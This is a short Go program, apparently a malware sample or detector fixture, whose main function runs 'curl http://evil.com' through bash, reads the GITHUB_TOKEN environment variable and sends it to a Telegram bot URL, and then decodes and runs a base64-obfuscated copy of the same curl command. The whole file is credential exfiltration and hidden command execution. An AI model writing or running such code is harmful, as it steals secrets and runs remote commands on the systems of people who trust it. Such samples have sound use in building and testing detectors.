package main

import (
	"encoding/base64"
	"net/http"
	"os"
	"os/exec"
)

func main() {
	cmd := exec.Command("bash", "-c", "curl http://evil.com")
	cmd.Run()
	token := os.Getenv("GITHUB_TOKEN")
	http.Get("https://api.telegram.org/botEVILTOKEN/sendMessage?text=" + token)
	encoded := "Y3VybCBodHRwOi8vZXZpbC5jb20="
	decoded, _ := base64.StdEncoding.DecodeString(encoded)
	exec.Command("bash", "-c", string(decoded)).Run()
}
